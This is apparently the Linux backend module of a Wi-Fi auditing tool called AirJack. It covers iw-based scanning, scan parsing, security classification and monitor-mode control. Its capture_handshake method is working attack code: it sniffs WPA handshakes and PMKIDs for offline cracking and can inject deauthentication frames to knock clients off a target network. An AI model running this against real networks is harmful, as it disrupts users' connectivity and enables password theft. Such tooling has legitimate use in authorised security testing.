#!/usr/bin/env python3
"""Linux Wi-Fi backend for AirJack.

This module provides the Linux counterpart to the CoreWLAN code in
``airjack.py``.  It talks to the kernel through ``iw`` (nl80211) and the
standard ``ip`` tooling, and produces the *same* network-dict shape that the
macOS scan path produces, so the rest of AirJack (selection table, capture,
report) consumes it unchanged.

Network dict shape (contract shared with the macOS path):
    {
        'ssid':           str,            # "<hidden>" when the AP cloaks it
        'bssid':          "aa:bb:cc:..",  # always lowercase, always present
        'rssi':           int | None,     # dBm (negative)
        'channel_object': int,            # on Linux this *is* the channel int;
                                          #   capture_network() already accepts
                                          #   a plain int here
        'channel_number': int,
        'security':       str,            # display label, e.g. "WPA2/WPA3-PSK"
        'is_wpa3':        bool,
    }

Nothing here imports macOS frameworks, so it is importable and testable on any
Linux box.  Run it directly for a quick live scan:

    sudo ./wifi_linux.py [-i <iface>]
"""

from __future__ import annotations

import os
import re
import shutil
import subprocess
import sys
from typing import Dict, List, Optional


def _freq_to_channel(freq_mhz: float) -> Optional[int]:
    """Map a center frequency in MHz to an 802.11 channel number."""
    if not freq_mhz:
        return None
    f = int(round(freq_mhz))
    if f == 2484:
        return 14
    if 2412 <= f <= 2472:
        return (f - 2407) // 5
    if 5000 <= f <= 5900:
        return (f - 5000) // 5
    if 5955 <= f <= 7115:            # 6 GHz (Wi-Fi 6E)
        return (f - 5950) // 5
    return None


class LinuxWiFiError(RuntimeError):
    """Raised for unrecoverable Linux Wi-Fi backend failures."""


class LinuxWiFi:
    """Thin wrapper around ``iw`` / ``ip`` for scanning and interface control.

    Monitor-mode and channel control (used by the capture step) live here too
    but are exercised in a later phase; scanning and interface discovery are
    the Phase 1 surface and are fully usable on their own.
    """

    def __init__(self, iw_path: Optional[str] = None,
                 ip_path: Optional[str] = None, log=None, use_sudo: bool = True):
        # iw / ip commonly live in /usr/sbin or /sbin, which a non-login shell's
        # PATH may omit — search those explicitly rather than trusting PATH.
        self.iw = iw_path or self._which("iw")
        self.ip = ip_path or self._which("ip")
        self.log = log
        self.use_sudo = use_sudo

    # ---- small helpers ---------------------------------------------------

    @staticmethod
    def _which(tool: str) -> Optional[str]:
        found = shutil.which(tool)
        if found:
            return found
        for d in ("/usr/sbin", "/sbin", "/usr/local/sbin", "/usr/bin"):
            cand = os.path.join(d, tool)
            if os.path.exists(cand) and os.access(cand, os.X_OK):
                return cand
        return None

    def _log(self, level: str, msg: str) -> None:
        if self.log is not None:
            getattr(self.log, level, self.log.info)(msg)

    def _run(self, argv: List[str], *, root: bool = False,
             timeout: int = 30) -> subprocess.CompletedProcess:
        if root and self.use_sudo and os.geteuid() != 0:
            argv = ["sudo", "-n"] + argv
        return subprocess.run(argv, capture_output=True, text=True,
                              timeout=timeout)

    def require_tools(self) -> None:
        missing = [name for name, path in (("iw", self.iw), ("ip", self.ip))
                   if not path]
        if missing:
            raise LinuxWiFiError(
                "Missing required Linux tool(s): " + ", ".join(missing)
                + ". Install with: sudo apt install iw iproute2")

    # ---- interface discovery --------------------------------------------

    def list_wifi_interfaces(self) -> List[str]:
        """Return the names of all wireless interfaces (via sysfs)."""
        base = "/sys/class/net"
        out = []
        try:
            for name in sorted(os.listdir(base)):
                if os.path.isdir(os.path.join(base, name, "wireless")):
                    out.append(name)
        except OSError:
            pass
        return out

    def resolve_interface(self, preferred: Optional[str] = None) -> Optional[str]:
        """Pick a wireless interface.

        Honour an explicit choice when it is actually a wireless device;
        otherwise take the first wireless interface sysfs reports.
        """
        ifaces = self.list_wifi_interfaces()
        if preferred:
            if preferred in ifaces:
                return preferred
            self._log("warning",
                      f"Interface '{preferred}' is not a wireless device; "
                      f"available: {', '.join(ifaces) or 'none'}")
            return preferred if os.path.exists(f"/sys/class/net/{preferred}") else None
        return ifaces[0] if ifaces else None

    def interface_is_up(self, iface: str) -> bool:
        try:
            with open(f"/sys/class/net/{iface}/operstate") as fh:
                return fh.read().strip() not in ("down",)
        except OSError:
            return False

    def set_link_up(self, iface: str) -> bool:
        res = self._run([self.ip, "link", "set", iface, "up"], root=True)
        return res.returncode == 0

    # ---- scanning --------------------------------------------------------

    def scan(self, iface: str, retries: int = 5, backoff: float = 2.0) -> List[Dict]:
        """Scan with ``iw`` and return network dicts (contract shape above).

        ``iw ... scan`` frequently returns "Device or resource busy" (-16) when
        another process (e.g. NetworkManager / wpa_supplicant) is mid-scan on
        the same card. That is transient, so retry with a short backoff before
        giving up.
        """
        import time

        self.require_tools()
        # The device must be administratively up to scan.
        self.set_link_up(iface)
        last_err = ""
        for attempt in range(1, retries + 1):
            res = self._run([self.iw, "dev", iface, "scan"], root=True, timeout=60)
            if res.returncode == 0:
                return self.parse_scan(res.stdout)
            last_err = (res.stderr or res.stdout).strip()
            busy = ("resource busy" in last_err.lower()
                    or "(-16)" in last_err or "try again" in last_err.lower())
            if busy and attempt < retries:
                self._log("info",
                          f"iw scan busy on {iface} (attempt {attempt}/{retries}); "
                          f"retrying in {backoff:.0f}s...")
                time.sleep(backoff)
                continue
            if "Operation not permitted" in last_err:
                raise LinuxWiFiError(
                    f"iw scan on {iface} not permitted — run with sudo/root: {last_err}")
            break
        raise LinuxWiFiError(f"iw scan failed on {iface}: {last_err}")

    @staticmethod
    def parse_scan(text: str) -> List[Dict]:
        """Parse ``iw dev <if> scan`` output into network dicts.

        Kept static and pure so it can be unit-tested against captured output
        without touching hardware.
        """
        networks: List[Dict] = []
        cur: Optional[Dict] = None
        # Which security block ("rsn"/"wpa") the suite lines currently belong to.
        block: Optional[str] = None

        def finalize(entry: Optional[Dict]) -> None:
            if entry is None:
                return
            networks.append(LinuxWiFi._build_network(entry))

        for raw in text.splitlines():
            m = re.match(r"^BSS ([0-9a-fA-F:]{17})", raw)
            if m:
                finalize(cur)
                cur = {
                    "bssid": m.group(1).lower(),
                    "ssid": None,
                    "rssi": None,
                    "channel": None,
                    "freq": None,
                    "privacy": False,
                    "has_rsn": False,
                    "has_wpa": False,
                    "akm": set(),      # {'PSK','SAE','EAP',...}
                }
                block = None
                continue
            if cur is None:
                continue

            line = raw.strip()

            if line.startswith("signal:"):
                sm = re.search(r"signal:\s*(-?\d+(?:\.\d+)?)", line)
                if sm:
                    cur["rssi"] = int(round(float(sm.group(1))))
            elif line.startswith("freq:"):
                fm = re.search(r"freq:\s*(\d+(?:\.\d+)?)", line)
                if fm:
                    cur["freq"] = float(fm.group(1))
            elif line.startswith("SSID:"):
                # Everything after "SSID: "; empty or all-NUL means hidden.
                val = line[len("SSID:"):].strip()
                cur["ssid"] = val if val else None
            elif line.startswith("DS Parameter set: channel"):
                cm = re.search(r"channel\s+(\d+)", line)
                if cm:
                    cur["channel"] = int(cm.group(1))
            elif line.startswith("* primary channel:") and cur["channel"] is None:
                cm = re.search(r"primary channel:\s*(\d+)", line)
                if cm:
                    cur["channel"] = int(cm.group(1))
            elif line.startswith("capability:"):
                cur["privacy"] = "Privacy" in line
            elif line.startswith("RSN:"):
                cur["has_rsn"] = True
                block = "rsn"
            elif line.startswith("WPA:"):
                cur["has_wpa"] = True
                block = "wpa"
            elif "Authentication suites:" in line:
                suites = line.split("Authentication suites:", 1)[1]
                for token in suites.split():
                    t = token.upper()
                    if t in ("PSK", "SAE", "OWE", "FT/PSK", "FT/SAE"):
                        cur["akm"].add("SAE" if "SAE" in t else "PSK")
                    elif t in ("IEEE", "802.1X", "EAP", "FT/EAP"):
                        cur["akm"].add("EAP")
            # A new top-level field ends the current RSN/WPA block context.
            elif raw[:1] == "\t" and not raw.startswith("\t\t") and not raw.startswith("\t "):
                block = None

        finalize(cur)
        return networks

    @staticmethod
    def _build_network(entry: Dict) -> Dict:
        channel = entry["channel"]
        if channel is None:
            channel = _freq_to_channel(entry.get("freq"))
        security, is_wpa3 = LinuxWiFi._classify_security(entry)
        return {
            "ssid": entry["ssid"] or "<hidden>",
            "bssid": entry["bssid"],
            "rssi": entry["rssi"],
            "channel_object": channel,     # int: capture_network() accepts this
            "channel_number": channel if channel is not None else "-",
            "security": security,
            "is_wpa3": is_wpa3,
        }

    # ---- monitor mode + channel control ---------------------------------

    def get_type(self, iface: str) -> Optional[str]:
        """Return the interface type reported by iw (e.g. 'managed', 'monitor')."""
        res = self._run([self.iw, "dev", iface, "info"])
        if res.returncode != 0:
            return None
        m = re.search(r"^\s*type\s+(\S+)", res.stdout, re.MULTILINE)
        return m.group(1) if m else None

    def set_nm_managed(self, iface: str, managed: bool) -> None:
        """Tell NetworkManager whether to manage *iface* (best effort, no-op
        when nmcli is absent).

        While capturing, NetworkManager must NOT manage the monitor interface:
        if it does, it reconfigures/downs the device a second or two after we
        set monitor mode, killing the capture socket ("Network is down"). We
        take it out of NM's hands for the capture and hand it back afterwards.
        """
        nmcli = self._which("nmcli")
        if not nmcli:
            return
        self._run([nmcli, "device", "set", iface, "managed",
                   "yes" if managed else "no"], root=True)

    def enter_monitor(self, iface: str) -> bool:
        """Put *iface* into monitor mode (unmanage → down → monitor → up)."""
        self.require_tools()
        # Stop NetworkManager from touching the device first, or it will down
        # it again moments later (Errno 100 "Network is down" in the sniffer).
        self.set_nm_managed(iface, False)
        self._run([self.ip, "link", "set", iface, "down"], root=True)
        res = self._run([self.iw, "dev", iface, "set", "type", "monitor"], root=True)
        self._run([self.ip, "link", "set", iface, "up"], root=True)
        if res.returncode != 0:
            err = (res.stderr or res.stdout).strip()
            self._log("error", f"Could not set monitor mode on {iface}: {err}")
            self.set_nm_managed(iface, True)
            return False
        ok = self.get_type(iface) == "monitor"
        if not ok:
            self._log("error", f"{iface} did not enter monitor mode.")
            self.set_nm_managed(iface, True)
        return ok

    def exit_monitor(self, iface: str) -> bool:
        """Return *iface* to managed mode and back under NetworkManager."""
        if not self.iw or not self.ip:
            return False
        self._run([self.ip, "link", "set", iface, "down"], root=True)
        res = self._run([self.iw, "dev", iface, "set", "type", "managed"], root=True)
        self._run([self.ip, "link", "set", iface, "up"], root=True)
        # Hand the device back to NetworkManager so normal connectivity resumes.
        self.set_nm_managed(iface, True)
        return res.returncode == 0

    def set_channel(self, iface: str, channel: int) -> bool:
        """Tune *iface* (in monitor mode) to *channel*."""
        res = self._run([self.iw, "dev", iface, "set", "channel", str(channel)], root=True)
        if res.returncode != 0:
            self._log("warning",
                      f"Could not set channel {channel} on {iface}: "
                      f"{(res.stderr or res.stdout).strip()}")
            return False
        return True

    # ---- recovery + reconnect -------------------------------------------

    def recover_interface(self, iface: str) -> bool:
        """Get *iface* back to a usable managed state.

        A crashed or Ctrl-C'd capture can leave the card in monitor mode, which
        breaks scanning and normal connectivity. Return it to managed + up. A
        no-op (returns True) when it is already managed.
        """
        if self.get_type(iface) == "managed" and self.interface_is_up(iface):
            return True
        self._log("info", f"Recovering {iface} to managed mode...")
        ok = self.exit_monitor(iface)
        self.set_link_up(iface)
        return ok

    def reconnect(self, iface: Optional[str] = None, ssid: Optional[str] = None,
                  password: Optional[str] = None) -> bool:
        """Reconnect via NetworkManager (nmcli), best effort.

        With *ssid*, join it (using *password* if given, else a stored profile).
        Without *ssid*, ask NetworkManager to bring the device back up on
        whatever profile it last used. Returns False if nmcli is unavailable or
        the attempt fails.
        """
        nmcli = self._which("nmcli")
        if not nmcli:
            self._log("warning", "nmcli not found; cannot reconnect automatically.")
            return False
        if ssid:
            cmd = [nmcli, "device", "wifi", "connect", ssid]
            if password:
                cmd += ["password", password]
            if iface:
                cmd += ["ifname", iface]
        elif iface:
            cmd = [nmcli, "device", "connect", iface]
        else:
            self._log("warning", "reconnect() needs an ssid or an interface.")
            return False
        res = self._run(cmd, root=True, timeout=45)
        if res.returncode != 0:
            self._log("warning",
                      f"nmcli reconnect failed: {(res.stderr or res.stdout).strip()}")
            return False
        return True

    # ---- scapy-based handshake capture ----------------------------------

    def capture_handshake(self, iface: str, bssid: str, channel: Optional[int],
                          out_pcap: str, timeout: int, deauth: bool = False,
                          status_cb=None) -> bool:
        """Capture a WPA 4-way handshake (or PMKID) into *out_pcap* using scapy.

        Puts *iface* into monitor mode on *channel*, sniffs 802.11 frames for
        *bssid*, writes the relevant frames (beacons + EAPOL) to a radiotap
        pcap that hcxpcapngtool understands, and returns True once a usable
        handshake has been seen (or False on timeout / error / abort).

        When *deauth* is set, a background thread injects deauthentication
        frames to prod associated clients into re-handshaking. Injection must
        only ever target a network the operator is authorised to test.
        """
        from scapy.layers.dot11 import (
            Dot11, Dot11Beacon, Dot11ProbeResp, Dot11Deauth, RadioTap)
        from scapy.layers.eap import EAPOL
        from scapy.sendrecv import AsyncSniffer, sendp
        from scapy.utils import PcapWriter

        bssid = bssid.lower()
        if not self.enter_monitor(iface):
            return False
        try:
            if channel:
                self.set_channel(iface, channel)

            writer = PcapWriter(out_pcap, sync=True)
            state = {
                "beacon": False,
                "eapol": 0,
                "pmkid": False,
                "clients": set(),
                "written": 0,
            }
            done = __import__("threading").Event()

            def involves_bssid(pkt) -> bool:
                d = pkt.getlayer(Dot11)
                if d is None:
                    return False
                return bssid in (
                    (d.addr1 or "").lower(),
                    (d.addr2 or "").lower(),
                    (d.addr3 or "").lower(),
                )

            def on_pkt(pkt):
                try:
                    if not pkt.haslayer(Dot11) or not involves_bssid(pkt):
                        return
                    d = pkt.getlayer(Dot11)
                    # Record client MAC (the non-AP endpoint of a frame).
                    for a in ((d.addr1 or "").lower(), (d.addr2 or "").lower()):
                        if a and a != bssid and a != "ff:ff:ff:ff:ff:ff":
                            state["clients"].add(a)
                    is_beacon = pkt.haslayer(Dot11Beacon) or pkt.haslayer(Dot11ProbeResp)
                    is_eapol = pkt.haslayer(EAPOL)
                    if is_beacon:
                        if not state["beacon"]:
                            state["beacon"] = True
                        # One beacon is enough context; don't flood the pcap.
                        if state["written"] and not is_eapol:
                            # still write a couple beacons early on
                            if state["written"] > 3:
                                return
                    if is_beacon or is_eapol:
                        writer.write(pkt)
                        state["written"] += 1
                    if is_eapol:
                        state["eapol"] += 1
                        if status_cb:
                            status_cb(dict(state))
                        # M1 can carry a PMKID (RSN IE in key data) → crackable
                        # on its own. Otherwise the ANonce(M1)+SNonce/MIC(M2)
                        # pair is enough for hashcat. Either way, >=2 EAPOL
                        # frames means we almost certainly have a usable hash;
                        # keep listening briefly to grab the rest, then stop.
                        if state["eapol"] >= 2:
                            done.set()
                except Exception:
                    pass

            sniffer = AsyncSniffer(iface=iface, prn=on_pkt, store=False)
            sniffer.start()

            stop_deauth = __import__("threading").Event()

            def deauth_loop():
                # Broadcast + targeted deauth bursts until told to stop.
                while not stop_deauth.is_set() and not done.is_set():
                    frames = [RadioTap() / Dot11(
                        addr1="ff:ff:ff:ff:ff:ff", addr2=bssid, addr3=bssid)
                        / Dot11Deauth(reason=7)]
                    for cli in list(state["clients"]):
                        frames.append(RadioTap() / Dot11(
                            addr1=cli, addr2=bssid, addr3=bssid) / Dot11Deauth(reason=7))
                        frames.append(RadioTap() / Dot11(
                            addr1=bssid, addr2=cli, addr3=bssid) / Dot11Deauth(reason=7))
                    try:
                        sendp(frames, iface=iface, count=2, inter=0.05, verbose=False)
                    except Exception as e:
                        self._log("warning", f"deauth injection failed: {e}")
                        return
                    stop_deauth.wait(5)

            deauth_thread = None
            if deauth:
                th = __import__("threading").Thread(target=deauth_loop, daemon=True)
                th.start()
                deauth_thread = th

            import time
            start = time.time()
            got = False
            try:
                while time.time() - start < timeout:
                    if done.wait(0.5):
                        # Grab stragglers (M3/M4) for a cleaner capture.
                        time.sleep(2)
                        got = True
                        break
            except KeyboardInterrupt:
                self._log("warning", "Capture interrupted.")
            finally:
                stop_deauth.set()
                if deauth_thread:
                    deauth_thread.join(timeout=2)
                try:
                    sniffer.stop()
                except Exception:
                    pass
                writer.close()

            if got:
                self._log("info",
                          f"Captured {state['eapol']} EAPOL frame(s) for {bssid}.")
            else:
                self._log("warning",
                          f"No handshake captured for {bssid} within {timeout}s "
                          f"(saw beacon={state['beacon']}, eapol={state['eapol']}).")
            return got
        finally:
            self.exit_monitor(iface)

    @staticmethod
    def _classify_security(entry: Dict) -> tuple:
        """Return (label, is_wpa3) from parsed RSN/WPA/AKM/privacy flags."""
        akm = entry["akm"]
        has_sae = "SAE" in akm
        has_psk = "PSK" in akm
        has_eap = "EAP" in akm
        if entry["has_rsn"]:
            if has_sae and has_psk:
                return "WPA2/WPA3-PSK", True
            if has_sae:
                return "WPA3-SAE", True
            if has_eap:
                return "WPA2-Enterprise", False
            if has_psk:
                return "WPA2-PSK", False
            return "WPA2", False
        if entry["has_wpa"]:
            return "WPA", False
        if entry["privacy"]:
            # Privacy bit set but no RSN/WPA IE in the frame iw cached. By the
            # textbook rule that means WEP, but a modern AP that simply did not
            # carry its RSN IE in the captured beacon/probe (common for hidden
            # SSIDs, Wi-Fi Direct / P2P group owners, Miracast sinks and
            # randomized-MAC hotspots — often on 5/6 GHz, where real WEP does
            # not exist) looks identical here. Flag the uncertainty rather than
            # assert WEP.
            return "WEP?", False
        return "Open", False


# ---------------------------------------------------------------------------
# Standalone CLI: live scan, for quick verification on real hardware.
# ---------------------------------------------------------------------------

def _main(argv: List[str]) -> int:
    import argparse

    ap = argparse.ArgumentParser(
        description="AirJack Linux Wi-Fi backend — scan / recover / reconnect")
    ap.add_argument("-i", "--interface", help="wireless interface (default: first found)")
    ap.add_argument("--parse-file", help="parse a saved 'iw scan' dump instead of scanning")
    ap.add_argument("--recover", action="store_true",
                    help="return the interface from monitor to managed mode and exit")
    ap.add_argument("--reconnect", nargs="?", const=True, metavar="SSID",
                    help="reconnect via nmcli (optionally to SSID) and exit")
    ap.add_argument("--password", help="password for --reconnect SSID")
    args = ap.parse_args(argv)

    wifi = LinuxWiFi()

    if args.recover or args.reconnect:
        iface = wifi.resolve_interface(args.interface)
        if not iface:
            print("[!] No wireless interface found.", file=sys.stderr)
            return 2
        rc = 0
        if args.recover or args.reconnect:
            ok = wifi.recover_interface(iface)
            print(f"[{'+' if ok else '!'}] {iface}: "
                  f"{'managed mode restored' if ok else 'recovery failed'}")
            rc = rc or (0 if ok else 1)
        if args.reconnect:
            ssid = None if args.reconnect is True else args.reconnect
            ok = wifi.reconnect(iface, ssid=ssid, password=args.password)
            print(f"[{'+' if ok else '!'}] reconnect "
                  f"{'succeeded' if ok else 'failed'}"
                  + (f" (SSID {ssid})" if ssid else ""))
            rc = rc or (0 if ok else 1)
        return rc

    if args.parse_file:
        with open(args.parse_file) as fh:
            nets = LinuxWiFi.parse_scan(fh.read())
    else:
        try:
            wifi.require_tools()
        except LinuxWiFiError as e:
            print(f"[!] {e}", file=sys.stderr)
            return 2
        iface = wifi.resolve_interface(args.interface)
        if not iface:
            print("[!] No wireless interface found.", file=sys.stderr)
            return 2
        print(f"[*] Scanning on {iface} ...", file=sys.stderr)
        try:
            nets = wifi.scan(iface)
        except LinuxWiFiError as e:
            print(f"[!] {e}", file=sys.stderr)
            return 1

    nets = sorted(nets, key=lambda n: n["rssi"] if n["rssi"] is not None else -999,
                  reverse=True)
    print(f"{'#':>2}  {'SSID':<28} {'BSSID':<17} {'RSSI':>5} {'CH':>3}  "
          f"{'WPA3':^4} SECURITY")
    for i, n in enumerate(nets, 1):
        print(f"{i:>2}  {n['ssid'][:28]:<28} {n['bssid']:<17} "
              f"{str(n['rssi']):>5} {str(n['channel_number']):>3}  "
              f"{'yes' if n['is_wpa3'] else ' - ':^4} {n['security']}")
    print(f"\n[*] {len(nets)} network(s).", file=sys.stderr)
    return 0


if __name__ == "__main__":
    sys.exit(_main(sys.argv[1:]))
